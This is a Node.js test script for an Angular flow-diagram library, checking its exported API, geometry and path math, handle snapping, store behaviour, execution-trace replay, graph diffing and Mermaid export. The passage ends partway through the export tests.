import assert from 'node:assert/strict';
import { existsSync, readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import { pathToFileURL } from 'node:url';
import '@angular/compiler';
import { createEnvironmentInjector, isSignal } from '@angular/core';

const coreBundlePath = resolve(
  'packages/flow/dist/fesm2022/neuralangular-angular-flow-core.mjs',
);
const layoutsBundlePath = resolve(
  'packages/flow/dist/fesm2022/neuralangular-angular-flow-layouts.mjs',
);
const mainBundlePath = resolve(
  'packages/flow/dist/fesm2022/neuralangular-angular-flow.mjs',
);

assert.ok(
  existsSync(coreBundlePath),
  `Missing core bundle at ${coreBundlePath}. Run build first.`,
);
assert.ok(
  existsSync(mainBundlePath),
  `Missing main bundle at ${mainBundlePath}. Run build first.`,
);

const core = await import(pathToFileURL(coreBundlePath).href);
const flow = await import(pathToFileURL(mainBundlePath).href);

// 1. Public API export verification (SSR-safe import in Node)
for (const symbol of [
  'screenToFlowPosition',
  'flowToScreenPosition',
  'zoomAtPoint',
  'snapPositionToGrid',
  'getNodesBounds',
  'calculateFitViewViewport',
  'getBezierPath',
  'getSimpleBezierPath',
  'getSmoothStepPath',
  'getStepPath',
  'getStraightPath',
  'getEdgePath',
  'getHandleAnchorPoint',
  'findNearestMagneticHandle',
  'addEdge',
  'applyNodeChanges',
  'applyEdgeChanges',
  'getConnectedEdges',
  'getIncomers',
  'getOutgoers',
  'resolveHelperLines',
  'layoutWorkflowGraph',
  'cloneSubgraph',
  'withDescendants',
  'serializeFlowFragment',
  'parseFlowFragment',
  'alignRects',
  'distributeRects',
  'reorderNodes',
  'getNodeZIndex',
  'arePortTypesCompatible',
  'resolveAbsolutePositions',
  'getEffectiveHiddenNodeIds',
  'clampChildPositionToParent',
  'computeExpandedParentBounds',
  'getSmartPath',
  'getWaypointPath',
  'getTreePath',
  'getOrthogonalRoute',
  'moveRouteSegment',
  'getPointOnPath',
  'getMarkerShape',
  'createsCycle',
  'findProximityConnection',
  'NFlowQuadtree',
  'buildNodeSpatialIndex',
  'buildHandleSpatialIndex',
  'getVisibleFlowRect',
  'resolveLodLevel',
  'queryVisibleNodeIds',
  'generateStressGraph',
]) {
  assert.equal(
    typeof core[symbol],
    'function',
    `Expected core.${symbol} to be exported.`,
  );
  assert.equal(
    typeof flow[symbol],
    'function',
    `Expected main bundle to re-export ${symbol}.`,
  );
}

for (const symbol of [
  'NFlowComponent',
  'NFlowHandleComponent',
  'NFlowDefaultNodeComponent',
  'NFlowGroupNodeComponent',
  'NFlowBackgroundComponent',
  'NFlowControlsComponent',
  'NFlowMiniMapComponent',
  'NFlowPanelComponent',
  'NFlowNodeResizerComponent',
  'NFlowNodeToolbarComponent',
  'NFlowContextMenuComponent',
  'NFlowCanvasEdgeLayerComponent',
  'NFlowNodeTemplateDirective',
  'NFlowStore',
  'N_FLOW_NODE_CONTEXT',
  'injectNFlow',
  'injectNFlowNode',
]) {
  assert.ok(
    symbol in flow,
    `Expected ${symbol} to be exported from @neuralangular/angular-flow.`,
  );
}

// 2. Coordinate & viewport math
{
  const vp = { x: 120, y: -45, zoom: 1.5 };
  const origin = { x: 30, y: 20 };
  const screenPt = { x: 450, y: 275 };
  const flowPt = core.screenToFlowPosition(screenPt, vp, origin);
  const backToScreen = core.flowToScreenPosition(flowPt, vp, origin);
  assert.ok(Math.abs(backToScreen.x - screenPt.x) < 1e-6);
  assert.ok(Math.abs(backToScreen.y - screenPt.y) < 1e-6);

  // zoomAtPoint keeps anchor fixed in flow space
  const anchor = { x: 320, y: 180 };
  const beforeFlow = core.screenToFlowPosition(anchor, vp);
  const zoomed = core.zoomAtPoint(vp, 2.25, anchor, 0.2, 3);
  const afterFlow = core.screenToFlowPosition(anchor, zoomed);
  assert.equal(zoomed.zoom, 2.25);
  assert.ok(Math.abs(beforeFlow.x - afterFlow.x) < 1e-6);
  assert.ok(Math.abs(beforeFlow.y - afterFlow.y) < 1e-6);

  // snapPositionToGrid
  assert.deepEqual(core.snapPositionToGrid({ x: 23, y: 41 }, [16, 16]), {
    x: 16,
    y: 48,
  });

  // getNodesBounds & fitView
  const bounds = core.getNodesBounds([
    { id: 'a', position: { x: 0, y: 0 }, width: 200, height: 100, data: {} },
    { id: 'b', position: { x: 400, y: 200 }, width: 200, height: 100, data: {} },
  ]);
  assert.deepEqual(bounds, { x: 0, y: 0, width: 600, height: 300 });

  const fitted = core.calculateFitViewViewport(
    bounds,
    { width: 1000, height: 600 },
    { padding: 0.1, minZoom: 0.2, maxZoom: 2 },
  );
  assert.ok(fitted.zoom >= 0.2 && fitted.zoom <= 2);
  // Bounds center (300, 150) should map to container center (500, 300)
  const centerScreen = core.flowToScreenPosition({ x: 300, y: 150 }, fitted);
  assert.ok(Math.abs(centerScreen.x - 500) < 1e-6);
  assert.ok(Math.abs(centerScreen.y - 300) < 1e-6);
}

// 3. SVG Path geometry engines (forward, loopback, perpendicular, same-side)
{
  const positions = ['top', 'right', 'bottom', 'left'];
  const edgeTypes = ['bezier', 'simplebezier', 'smoothstep', 'step', 'straight'];

  for (const edgeType of edgeTypes) {
    for (const sp of positions) {
      for (const tp of positions) {
        const res = core.getEdgePath(edgeType, {
          sourceX: 100,
          sourceY: 120,
          sourcePosition: sp,
          targetX: 420,
          targetY: 260,
          targetPosition: tp,
        });
        assert.ok(
          res.path.startsWith('M100,120'),
          `Path for ${edgeType} (${sp}->${tp}) must start at source.`,
        );
        assert.ok(Number.isFinite(res.labelX) && Number.isFinite(res.labelY));

        // Loopback (target behind source)
        const loopRes = core.getEdgePath(edgeType, {
          sourceX: 420,
          sourceY: 120,
          sourcePosition: sp,
          targetX: 100,
          targetY: 120,
          targetPosition: tp,
        });
        assert.ok(loopRes.path.startsWith('M420,120'));
        assert.ok(
          Number.isFinite(loopRes.labelX) && Number.isFinite(loopRes.labelY),
        );
      }
    }
  }

  const smooth = core.getSmoothStepPath({
    sourceX: 0,
    sourceY: 0,
    sourcePosition: 'right',
    targetX: 200,
    targetY: 100,
    targetPosition: 'left',
    borderRadius: 10,
  });
  assert.ok(smooth.path.includes('Q'), 'SmoothStep path should emit rounded Q bends.');

  const sharp = core.getStepPath({
    sourceX: 0,
    sourceY: 0,
    sourcePosition: 'right',
    targetX: 200,
    targetY: 100,
    targetPosition: 'left',
  });
  assert.ok(!sharp.path.includes('Q'), 'Step path should use sharp corners.');
}

// 4. Magnetic snapping & connection validation
{
  const nodesMap = new Map([
    ['n1', { id: 'n1', position: { x: 0, y: 0 }, data: {} }],
    ['n2', { id: 'n2', position: { x: 300, y: 100 }, data: {} }],
    ['n3', { id: 'n3', position: { x: 300, y: 240 }, data: {} }],
  ]);

  const handles = [
    {
      id: 'out',
      nodeId: 'n1',
      type: 'source',
      position: 'right',
      x: 200,
      y: 40,
      width: 12,
      height: 12,
      isConnectable: true,
    },
    {
      id: 'in-self',
      nodeId: 'n1',
      type: 'target',
      position: 'left',
      x: 0,
      y: 40,
      width: 12,
      height: 12,
      isConnectable: true,
    },
    {
      id: 'in',
      nodeId: 'n2',
      type: 'target',
      position: 'left',
      x: 0,
      y: 40,
      width: 12,
      height: 12,
      isConnectable: true,
    },
    {
      id: 'out-2',
      nodeId: 'n2',
      type: 'source',
      position: 'right',
      x: 200,
      y: 40,
      width: 12,
      height: 12,
      isConnectable: true,
    },
    {
      id: 'in',
      nodeId: 'n3',
      type: 'target',
      position: 'left',
      x: 0,
      y: 40,
      width: 12,
      height: 12,
      isConnectable: true,
    },
  ];

  // Snap to n2:in (at flow coords 306, 146) when cursor is within radius 40
  const snapped = core.findNearestMagneticHandle(
    { x: 290, y: 155 },
    { nodeId: 'n1', handleId: 'out', handleType: 'source' },
    nodesMap,
    handles,
    { connectionRadius: 40 },
  );
  assert.ok(snapped, 'Expected magnetic snap to n2:in.');
  assert.equal(snapped.nodeId, 'n2');
  assert.equal(snapped.valid, true);
  assert.deepEqual(snapped.connection, {
    source: 'n1',
    sourceHandle: 'out',
    target: 'n2',
    targetHandle: 'in',
  });

  // Out of magnetic radius -> null
  const miss = core.findNearestMagneticHandle(
    { x: 180, y: 155 },
    { nodeId: 'n1', handleId: 'out', handleType: 'source' },
    nodesMap,
    handles,
    { connectionRadius: 40 },
  );
  assert.equal(miss, null);

  // Self-connection returns snapTarget with valid: false when allowSelfConnections=false
  const selfSnap = core.findNearestMagneticHandle(
    { x: 8, y: 44 },
    { nodeId: 'n1', handleId: 'out', handleType: 'source' },
    nodesMap,
    handles,
    { connectionRadius: 30, allowSelfConnections: false },
  );
  assert.ok(selfSnap);
  assert.equal(selfSnap.valid, false);

  // Reverse drag (from target n2:in to source n1:out) normalizes connection direction
  const reverseSnap = core.findNearestMagneticHandle(
    { x: 204, y: 45 },
    { nodeId: 'n2', handleId: 'in', handleType: 'target' },
    nodesMap,
    handles,
    { connectionRadius: 30 },
  );
  assert.ok(reverseSnap);
  assert.equal(reverseSnap.valid, true);
  assert.deepEqual(reverseSnap.connection, {
    source: 'n1',
    sourceHandle: 'out',
    target: 'n2',
    targetHandle: 'in',
  });

  // Custom isValidConnection marks snap invalid while still snapping magnetically
  const rejected = core.findNearestMagneticHandle(
    { x: 305, y: 285 },
    { nodeId: 'n1', handleId: 'out', handleType: 'source' },
    nodesMap,
    handles,
    {
      connectionRadius: 30,
      isValidConnection: (conn) => conn.target !== 'n3',
    },
  );
  assert.ok(rejected);
  assert.equal(rejected.nodeId, 'n3');
  assert.equal(rejected.valid, false);
}

// 5. Graph mutation helpers
{
  const e1 = core.addEdge(
    { source: 'a', target: 'b', sourceHandle: 'out', targetHandle: 'in' },
    [],
    { type: 'smoothstep', animated: true },
  );
  assert.equal(e1.length, 1);
  assert.equal(e1[0].type, 'smoothstep');

  // Deduplicate exact same connection
  const e2 = core.addEdge(
    { source: 'a', target: 'b', sourceHandle: 'out', targetHandle: 'in' },
    e1,
  );
  assert.equal(e2.length, 1);

  const nodes = [
    { id: 'a', position: { x: 0, y: 0 }, data: {} },
    { id: 'b', position: { x: 200, y: 0 }, data: {} },
    { id: 'c', position: { x: 400, y: 0 }, data: {} },
  ];
  const edges = core.addEdge({ source: 'b', target: 'c' }, e1);
  assert.equal(core.getIncomers('b', nodes, edges)[0].id, 'a');
  assert.equal(core.getOutgoers('b', nodes, edges)[0].id, 'c');
  assert.equal(core.getConnectedEdges(['b'], edges).length, 2);

  const updatedNodes = core.applyNodeChanges(
    [
      { type: 'position', id: 'a', position: { x: 50, y: 60 } },
      { type: 'select', id: 'b', selected: true },
      { type: 'remove', id: 'c' },
    ],
    nodes,
  );
  assert.equal(updatedNodes.length, 2);
  assert.deepEqual(updatedNodes[0].position, { x: 50, y: 60 });
  assert.equal(updatedNodes[1].selected, true);
}

// 6. Angular NFlowStore reactive integration in Node (SSR-safe DI)
{
  const injector = createEnvironmentInjector([flow.NFlowStore]);
  const store = injector.get(flow.NFlowStore);

  store.setContainerBounds({ x: 0, y: 0 }, { width: 1200, height: 800 });
  store.configure({
    defaultEdgeOptions: {
      type: 'smoothstep',
      animation: 'both',
      markerEnd: 'arrowclosed',
    },
  });

  store.setNodes([
    { id: 'start', position: { x: 40, y: 100 }, width: 200, height: 80, data: { label: 'Start' } },
    { id: 'end', position: { x: 420, y: 180 }, width: 200, height: 80, data: { label: 'End' } },
  ]);

  store.registerHandle({
    id: 'out',
    nodeId: 'start',
    type: 'source',
    position: 'right',
    x: 194,
    y: 34,
    width: 12,
    height: 12,
    isConnectable: true,
  });
  store.registerHandle({
    id: 'in',
    nodeId: 'end',
    type: 'target',
    position: 'left',
    x: -6,
    y: 34,
    width: 12,
    height: 12,
    isConnectable: true,
  });

  // Start magnetic drag from start:out and move within radius of end:in (at 420, 220)
  store.startConnection('start', 'out', 'source', 'right');
  store.updateConnection({ x: 410, y: 215 });

  const liveLine = store.resolvedConnectionLine();
  assert.ok(liveLine, 'Expected active connection line.');
  assert.ok(liveLine.snapTarget?.valid, 'Expected magnetic valid snap.');
  assert.equal(liveLine.snapTarget?.nodeId, 'end');

  const created = store.completeConnection();
  assert.ok(created);
  assert.equal(store.edges().length, 1);
  assert.equal(store.resolvedEdges().length, 1);
  assert.equal(store.resolvedEdges()[0].animation, 'both');
  assert.ok(store.resolvedMarkers().length >= 1);

  // Snap-to-grid node drag
  store.configure({ snapToGrid: true, snapGrid: [16, 16] });
  store.moveNodesByStartPositions(
    new Map([['start', { x: 40, y: 100 }]]),
    13,
    9,
  );
  assert.deepEqual(store.nodesById().get('start').position, { x: 48, y: 112 });

  // Marquee selection & deleteSelected
  store.selectInFlowRect({ x: 400, y: 150, width: 250, height: 120 });
  assert.equal(store.selectedNodes().length, 1);
  assert.equal(store.selectedNodes()[0].id, 'end');

  store.deleteSelected();
  assert.equal(store.nodes().length, 1);
  assert.equal(store.edges().length, 0);

  // Snapshot serialization
  const snapshot = store.toObject();
  assert.equal(snapshot.nodes.length, 1);
  assert.equal(typeof snapshot.viewport.zoom, 'number');

  // 7. v0.1.0: Helper Lines, DAG Auto-Layout, Subgraph Clone, Typed Ports
  assert.equal(core.arePortTypesCompatible('prompt', 'prompt'), true);
  assert.equal(core.arePortTypesCompatible('media', 'vector'), false);
  assert.equal(core.arePortTypesCompatible('media', 'any'), true);
  assert.equal(core.arePortTypesCompatible(undefined, 'json'), true);

  const hl = core.resolveHelperLines(
    'drag',
    { x: 103, y: 204 },
    { width: 200, height: 80 },
    [
      { id: 'drag', position: { x: 103, y: 204 }, width: 200, height: 80, data: {} },
      { id: 'ref', position: { x: 100, y: 400 }, width: 200, height: 80, data: {} },
      { id: 'ref2', position: { x: 500, y: 200 }, width: 200, height: 80, data: {} },
    ],
    undefined,
    undefined,
    7,
  );
  assert.deepEqual(hl.snappedPosition, { x: 100, y: 200 });
  assert.equal(hl.lines.length, 2);

  // Cycle-safe layered DAG layout (LR & TB)
  const layoutNodes = [
    { id: 'a', position: { x: 500, y: 500 }, width: 200, height: 80, data: {} },
    { id: 'b', position: { x: 0, y: 0 }, width: 200, height: 80, data: {} },
    { id: 'c', position: { x: 10, y: 10 }, width: 200, height: 80, data: {} },
  ];
  const layoutEdges = [
    { id: 'e1', source: 'a', target: 'b' },
    { id: 'e2', source: 'b', target: 'c' },
    { id: 'e3', source: 'c', target: 'a' }, // cycle should not hang
  ];
  const lr = core.layoutWorkflowGraph(layoutNodes, layoutEdges, undefined, { direction: 'LR' });
  const mapLR = new Map(lr.map((n) => [n.id, n]));
  assert.ok(mapLR.get('a').position.x < mapLR.get('b').position.x);
  assert.ok(mapLR.get('b').position.x < mapLR.get('c').position.x);

  const tb = core.layoutWorkflowGraph(layoutNodes, layoutEdges, undefined, { direction: 'TB' });
  const mapTB = new Map(tb.map((n) => [n.id, n]));
  assert.ok(mapTB.get('a').position.y < mapTB.get('b').position.y);

  // Subgraph clone preserves internal edges & remaps IDs
  const cloned = core.cloneSubgraph(
    [layoutNodes[0], layoutNodes[1]],
    layoutEdges,
    { offset: { x: 50, y: 50 } },
  );
  assert.equal(cloned.nodes.length, 2);
  assert.equal(cloned.edges.length, 1);
  assert.equal(cloned.edges[0].source, cloned.nodes[0].id);
  assert.equal(cloned.edges[0].target, cloned.nodes[1].id);

  // 8. v0.1.0 NFlowStore: Undo/Redo, Copy/Paste/Duplicate, Resize, Status, AutoLayout, Edge Reconnect
  store.clearHistory();
  store.setNodes([
    { id: 'n1', position: { x: 20, y: 20 }, width: 200, height: 80, data: { label: 'N1' } },
    { id: 'n2', position: { x: 320, y: 20 }, width: 200, height: 80, data: { label: 'N2' } },
    { id: 'n3', position: { x: 320, y: 180 }, width: 200, height: 80, data: { label: 'N3' } },
  ]);
  store.setEdges([{ id: 'e-1-2', source: 'n1', target: 'n2', sourceHandle: 'out', targetHandle: 'in' }]);

  // Register typed ports
  store.registerHandle({
    id: 'out', nodeId: 'n1', type: 'source', position: 'right', portType: 'prompt',
    x: 194, y: 34, width: 12, height: 12, isConnectable: true,
  });
  store.registerHandle({
    id: 'in', nodeId: 'n2', type: 'target', position: 'left', portType: 'prompt',
    x: -6, y: 34, width: 12, height: 12, isConnectable: true,
  });
  store.registerHandle({
    id: 'in', nodeId: 'n3', type: 'target', position: 'left', portType: 'prompt',
    x: -6, y: 34, width: 12, height: 12, isConnectable: true,
  });

  // Edge reconnection from n2 -> n3
  store.startEdgeReconnect('e-1-2', 'target');
  store.updateConnection({ x: 320, y: 220 });
  const rewired = store.completeConnection();
  assert.ok(rewired);
  assert.equal(store.edges()[0].target, 'n3');
  assert.equal(store.canUndo(), true);

  // Undo restores edge to n2; Redo restores edge to n3
  assert.equal(store.undo(), true);
  assert.equal(store.edges()[0].target, 'n2');
  assert.equal(store.redo(), true);
  assert.equal(store.edges()[0].target, 'n3');

  // Copy & Paste subgraph
  store.selectNode('n1', false);
  store.selectNode('n3', true);
  assert.equal(store.copySelected(), 2);
  const pasted = await store.paste();
  assert.equal(pasted.length, 2);
  assert.equal(store.nodes().length, 5);
  assert.equal(store.edges().length, 2); // internal edge n1->n3 cloned too!

  // Resize & Status
  store.resizeNode('n1', { x: 10, y: 15, width: 280, height: 140 });
  assert.equal(store.nodesById().get('n1').width, 280);
  store.setNodeStatus('n1', 'running');
  assert.equal(store.nodesById().get('n1').status, 'running');

  // Auto-layout
  assert.equal(await store.autoLayout({ direction: 'TB', fitView: false }), true);
  assert.ok(store.canUndo());

  // 9. v0.2.0: Subflows, Collapsible Groups, Smart A* Routing, Waypoints, Proximity & Drop-to-Add
  const groupNodes = [
    { id: 'g1', type: 'group', position: { x: 100, y: 50 }, width: 320, height: 240, data: { label: 'Subflow' } },
    { id: 'c1', parentId: 'g1', position: { x: 30, y: 60 }, width: 160, height: 60, data: {} },
    { id: 'ext', position: { x: 560, y: 120 }, width: 160, height: 60, data: {} },
  ];
  const absMap = core.resolveAbsolutePositions(groupNodes);
  assert.deepEqual(absMap.get('c1'), { x: 130, y: 110 });

  // Obstacle-avoiding A* smart routing avoids an intervening obstacle rectangle
  const smartRes = core.getSmartPath({
    sourceX: 0,
    sourceY: 100,
    sourcePosition: 'right',
    targetX: 400,
    targetY: 100,
    targetPosition: 'left',
    obstacles: [{ x: 150, y: 40, width: 100, height: 120 }],
  });
  assert.ok(smartRes.path.startsWith('M0,100'));
  assert.ok(smartRes.path.includes('Q'), 'Smart A* detour should produce rounded corners around the obstacle.');

  // Waypoint path
  const wpRes = core.getWaypointPath({ x: 0, y: 0 }, { x: 200, y: 0 }, [{ x: 100, y: 90 }], { type: 'straight' });
  assert.ok(wpRes.path.includes('Q100,90'));
  const wpStep = core.getWaypointPath({ x: 0, y: 0 }, { x: 200, y: 0 }, [{ x: 100, y: 90 }], { type: 'step' });
  assert.ok(wpStep.points.length > 4 && !wpStep.path.includes('Q'));

  // Collapsible group hides child & re-anchors external edge to collapsed group
  store.setNodes(groupNodes);
  store.setEdges([{ id: 'e-c1-ext', source: 'c1', target: 'ext' }]);
  assert.equal(store.visibleNodes().length, 3);
  store.toggleGroupCollapse('g1');
  assert.equal(store.effectiveHiddenNodeIds().has('c1'), true);
  assert.equal(store.visibleNodes().length, 2);
  assert.equal(store.resolvedEdges().length, 1, 'External edge should stay visible re-anchored to collapsed group.');

  // Editable edge waypoints in NFlowStore (verifies both snap-to-grid and free movement)
  store.addEdgeWaypoint('e-c1-ext', { x: 420, y: 60 });
  assert.equal(store.edges()[0].waypoints.length, 1);
  store.moveEdgeWaypoint('e-c1-ext', 0, { x: 430, y: 75 });
  assert.deepEqual(store.edges()[0].waypoints[0], { x: 432, y: 80 });
  store.configure({ snapToGrid: false });
  store.moveEdgeWaypoint('e-c1-ext', 0, { x: 430, y: 75 });
  assert.deepEqual(store.edges()[0].waypoints[0], { x: 430, y: 75 });
  store.removeEdgeWaypoint('e-c1-ext', 0);
  assert.equal(store.edges()[0].waypoints, undefined);

  // Drop-to-Add Node callback when releasing wire in open canvas space
  let droppedOnPane = null;
  store.bindHostCallbacks({
    onConnectDropOnPaneCommit: (evt) => {
      droppedOnPane = evt;
    },
  });
  store.toggleGroupCollapse('g1'); // expand back
  store.startConnection('ext', 'out', 'source', 'right');
  store.updateConnection({ x: 920, y: 240 });
  store.completeConnection({ x: 920, y: 240 });
  assert.ok(droppedOnPane, 'Expected connectDropOnPane callback on open-canvas release.');
  assert.equal(droppedOnPane.fromNodeId, 'ext');

  // Grouping selected root nodes & ungrouping
  store.setNodes([
    { id: 'r1', position: { x: 40, y: 40 }, width: 180, height: 80, selected: true, data: {} },
    { id: 'r2', position: { x: 40, y: 160 }, width: 180, height: 80, selected: true, data: {} },
  ]);
  const createdGroup = store.groupSelectedNodes({ label: 'Grouped Flow' });
  assert.ok(createdGroup);
  assert.equal(store.nodesById().get('r1').parentId, createdGroup.id);
  store.ungroupNode(createdGroup.id);
  assert.equal(store.nodesById().get('r1').parentId, undefined);

  // 10. v0.3.0: High-Scale 5,000-Node Quadtree, Viewport Culling, LOD & Telemetry
  const stress5k = core.generateStressGraph(5000);
  assert.equal(stress5k.nodes.length, 5000);
  assert.ok(stress5k.edges.length > 5000);

  const abs5k = core.resolveAbsolutePositions(stress5k.nodes);
  const quad5k = core.buildNodeSpatialIndex(stress5k.nodes, abs5k);
  const queryBox = { x: 0, y: 0, width: 1200, height: 800 };
  const quadHits = new Set(quad5k.queryRect(queryBox).map((h) => h.id));
  const bruteHits = new Set(
    stress5k.nodes
      .filter((n) =>
        core.rectsIntersect(queryBox, {
          x: n.position.x,
          y: n.position.y,
          width: n.width,
          height: n.height,
        }),
      )
      .map((n) => n.id),
  );
  assert.deepEqual(quadHits, bruteHits, 'Quadtree queryRect must match brute-force exact hits on 5,000 nodes.');
  assert.ok(quadHits.size > 0 && quadHits.size < 100);

  // LOD resolution tiers
  assert.equal(core.resolveLodLevel(1.0), 'full');
  assert.equal(core.resolveLodLevel(0.42), 'simplified');
  assert.equal(core.resolveLodLevel(0.2), 'minimal');

  // NFlowStore viewport culling & telemetry on 1,200 nodes
  const stress1k = core.generateStressGraph(1200);
  store.setNodes(stress1k.nodes);
  store.setEdges(stress1k.edges);
  store.setContainerBounds({ x: 0, y: 0 }, { width: 1280, height: 720 });
  store.setViewport({ x: 0, y: 0, zoom: 1 });
  store.configure({
    onlyRenderVisibleElements: true,
    viewportOverscan: 200,
    lodEnabled: true,
    canvasEdgeLayer: true,
  });

  const statsFull = store.performanceStats();
  assert.equal(statsFull.totalNodes, 1200);
  assert.ok(statsFull.renderedNodes > 0 && statsFull.renderedNodes < 120);
  assert.ok(statsFull.culledNodes > 1050, 'Expected >1,050 nodes culled outside viewport.');
  assert.equal(statsFull.lodLevel, 'full');
  assert.equal(statsFull.edgeRenderer, 'canvas');

  // Zoom out triggers automatic LOD transitions
  store.setViewport({ x: 0, y: 0, zoom: 0.4 });
  assert.equal(store.lodLevel(), 'simplified');
  store.setViewport({ x: 0, y: 0, zoom: 0.2 });
  assert.equal(store.lodLevel(), 'minimal');

  injector.destroy();
}

// 6b. NFlowStore state is read-only and changes through actions
{
  const injector = createEnvironmentInjector([flow.NFlowStore]);
  const store = injector.get(flow.NFlowStore);

  // configure() changes only the options it is given.
  store.configure({ minZoom: 0.5, connectionMode: 'loose' });
  assert.equal(store.minZoom(), 0.5);
  assert.equal(store.connectionMode(), 'loose');
  assert.equal(store.maxZoom(), 3);

  // `undefined` leaves an option alone, except isValidConnection, which it clears.
  const validator = () => true;
  store.configure({ isValidConnection: validator });
  assert.equal(store.isValidConnection(), validator);
  store.configure({ minZoom: undefined, isValidConnection: undefined });
  assert.equal(store.minZoom(), 0.5);
  assert.equal(store.isValidConnection(), undefined);

  store.setContainerBounds({ x: 10, y: 20 }, { width: 640, height: 480 });
  assert.deepEqual(store.containerOrigin(), { x: 10, y: 20 });
  assert.deepEqual(store.containerSize(), { width: 640, height: 480 });

  // No public signal can be written. The types of private members are not there.
  assert.equal(isSignal(store.nodes), true);
  assert.equal('set' in store.nodes, false);
  const types = readFileSync(
    new URL(
      '../../packages/flow/dist/types/neuralangular-angular-flow.d.ts',
      import.meta.url,
    ),
    'utf8',
  );
  const storeTypes = types.match(/declare class NFlowStore \{[\s\S]*?\n\}/)[0];
  assert.ok(storeTypes.includes('readonly nodes: '));
  assert.equal(storeTypes.includes('WritableSignal'), false);

  injector.destroy();
}

// ============================================================================
// 11. v0.4.0 Execution Trace, Time-Travel Replay, Payload Inspector & Diff
// ============================================================================
{
  const {
    createExecutionTrace,
    appendExecutionEvent,
    reconstructExecutionStateAt,
    summarizeExecutionState,
    diffWorkflowGraphs,
  } = core;

  let trace = createExecutionTrace('run-test', 'Unit Test Run', 1000);
  trace = appendExecutionEvent(trace, {
    id: 'e0',
    timestamp: 1000,
    kind: 'run-start',
    label: 'Start',
  });
  trace = appendExecutionEvent(trace, {
    id: 'e1',
    timestamp: 1050,
    kind: 'node-status',
    nodeId: 'n1',
    status: 'running',
  });
  trace = appendExecutionEvent(trace, {
    id: 'e2',
    timestamp: 1120,
    kind: 'node-status',
    nodeId: 'n1',
    status: 'success',
    latencyMs: 70,
    tokens: 150,
    costUsd: 0.001,
    outputPayload: { ok: true, count: 3 },
  });
  trace = appendExecutionEvent(trace, {
    id: 'e3',
    timestamp: 1140,
    kind: 'edge-transfer',
    edgeId: 'e-1-2',
    status: 'success',
    tokens: 150,
    latencyMs: 12,
    payload: { items: ['a', 'b', 'c'] },
  });
  trace = appendExecutionEvent(trace, {
    id: 'e4',
    timestamp: 1250,
    kind: 'run-complete',
    status: 'success',
  });

  // Time-travel at step 1: n1 is running, edge not transferred yet
  const at1 = reconstructExecutionStateAt(trace, 1);
  assert.equal(at1.nodeTelemetry['n1'].status, 'running');
  assert.equal(at1.edgeTelemetry['e-1-2'], undefined);

  // Time-travel at step 3: edge transfer is actively pulsing with byte count
  const at3 = reconstructExecutionStateAt(trace, 3);
  assert.equal(at3.nodeTelemetry['n1'].status, 'success');
  assert.equal(at3.edgeTelemetry['e-1-2'].active, true);
  assert.ok((at3.edgeTelemetry['e-1-2'].bytes ?? 0) > 10);

  // Time-travel at final step 4: run completed, active pulse cleared
  const at4 = reconstructExecutionStateAt(trace, 4);
  assert.equal(at4.status, 'success');
  assert.equal(at4.edgeTelemetry['e-1-2'].active, false);

  const summary = summarizeExecutionState(at4);
  assert.equal(summary.succeeded, 1);
  assert.equal(summary.totalLatencyMs, 70);
  assert.equal(summary.totalTokens, 150);
  assert.equal(summary.edgeTransfers, 1);

  // Visual Graph Diff
  const baseSnap = {
    nodes: [
      { id: 'a', position: { x: 0, y: 0 }, data: { label: 'A' } },
      { id: 'b', position: { x: 200, y: 0 }, data: { label: 'B' } },
      { id: 'c', position: { x: 400, y: 0 }, data: { label: 'C' } },
    ],
    edges: [{ id: 'e-ab', source: 'a', target: 'b' }],
  };
  const nextSnap = {
    nodes: [
      { id: 'a', position: { x: 0, y: 0 }, data: { label: 'A' } },
      { id: 'b', position: { x: 260, y: 0 }, data: { label: 'B v2' } },
      { id: 'd', position: { x: 500, y: 100 }, data: { label: 'D' } },
    ],
    edges: [
      { id: 'e-ab', source: 'a', target: 'b', label: 'updated' },
      { id: 'e-bd', source: 'b', target: 'd' },
    ],
  };

  const diff = diffWorkflowGraphs(baseSnap, nextSnap);
  assert.equal(diff.summary.unchangedNodes, 1);
  assert.equal(diff.summary.modifiedNodes, 1);
  assert.equal(diff.summary.addedNodes, 1);
  assert.equal(diff.summary.removedNodes, 1);
  assert.equal(diff.summary.modifiedEdges, 1);
  assert.equal(diff.summary.addedEdges, 1);
  assert.ok(diff.nodes['b'].changedFields.includes('position'));
  assert.ok(diff.nodes['b'].changedFields.includes('data'));
  assert.equal(diff.nodes['c'].status, 'removed');
  assert.equal(diff.nodes['d'].status, 'added');

  // NFlowStore integration + SSR component export check
  assert.ok(flow.NFlowExecutionBarComponent);
  assert.ok(flow.NFlowPayloadInspectorComponent);

  const injector = createEnvironmentInjector([flow.NFlowStore]);
  const store = injector.get(flow.NFlowStore);
  store.setNodes(nextSnap.nodes);
  store.setEdges(nextSnap.edges);

  store.loadExecutionTrace(trace, 3);
  assert.equal(store.isReplaying(), true);
  assert.equal(store.replayStepIndex(), 3);
  assert.equal(store.executionSummary().totalTokens, 150);

  store.inspectEdge('e-1-2');
  assert.deepEqual(store.inspectedTarget(), { kind: 'edge', id: 'e-1-2' });

  const storeDiff = store.compareWithSnapshot(baseSnap);
  assert.equal(storeDiff.summary.addedNodes, 1);
  assert.equal(store.getNodeDiff('d')?.status, 'added');

  store.clearExecution();
  store.clearGraphDiff();
  assert.equal(store.hasExecutionData(), false);
  assert.equal(store.graphDiff(), null);

  injector.destroy();
}

// ============================================================================
// 12. v0.5.0 Export (Mermaid/SVG/Schema), Collab Bus, Quick-Add & WCAG A11y
// ============================================================================
{
  const {
    exportFlowToMermaid,
    importMermaidToFlow,
    exportFlowToSvg,
    exportFlowToJsonSchema,
    createInMemoryCollabBus,
  } = core;

  const sampleNodes = [
    { id: 'trigger', position: { x: 0, y: 100 }, data: { title: 'User Prompt' } },
    { id: 'grp', type: 'group', position: { x: 240, y: 20 }, width: 260, height: 220, data: { label: 'Subflow' } },
    { id: 'rag', parentId: 'grp', position: { x: 20, y: 60 }, data: { title: 'Vector RAG' } },
    { id: 'out', position: { x: 560, y: 100 }, data: { title: 'Synthesizer' } },
  ];
  const sampleEdges = [
    { id: 'e1', source: 'trigger', target: 'rag', label: 'query' },
    { id: 'e2', source: 'rag', target: 'out', label: 'context' },
  ];

  // Bidirectional Mermaid export & import
  const mermaid = exportFlowToMermaid(sampleNodes, sampleEdges, { direction: 'LR' });
  assert.ok(mermaid.startsWith('flowchart LR'));
  assert.ok(mermaid.includes('subgraph grp["Subflow"]'));
  assert.ok(mermaid.includes('trigger -->|"query"| rag'));

  const imported = importMermaidToFlow(mermaid);
  assert.equal(imported.direction, 'LR');
